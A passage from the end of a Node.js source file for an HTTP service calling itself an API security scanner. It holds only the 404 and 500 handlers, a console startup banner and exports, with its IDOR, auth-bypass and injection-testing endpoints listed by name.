    res.end(JSON.stringify({
      success: false,
      error: 'Not Found',
      availableEndpoints: {
        'POST /api/scan': 'Full comprehensive API security scan',
        'POST /api/test/idor': 'IDOR/BOLA vulnerability testing',
        'POST /api/test/auth': 'Authentication bypass testing',
        'POST /api/test/injection': 'Injection vulnerability testing (SQLi, NoSQL, XSS, Command)',
        'GET /health': 'Health check and service information'
      },
      timestamp: new Date()
    }, null, 2));

  } catch (error) {
    console.error('Server error:', error);
    res.writeHead(500);
    res.end(JSON.stringify({
      success: false,
      error: 'Internal server error',
      timestamp: new Date()
    }));
  }
});

// Start the server
server.listen(PORT, () => {
  console.log(`
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║   🛡️  API Security Scanner v2.0 - Production Ready          ║
║                                                              ║
║   Service running on port: ${PORT}                             ║
║                                                              ║
║   Available Endpoints:                                       ║
║   • POST /api/scan          - Full security scan             ║
║   • POST /api/test/idor     - IDOR testing                   ║
║   • POST /api/test/auth     - Auth bypass testing            ║
║   • POST /api/test/injection - Injection testing             ║
║   • GET  /health            - Health check                   ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
  `);
});

export { server, PORT };
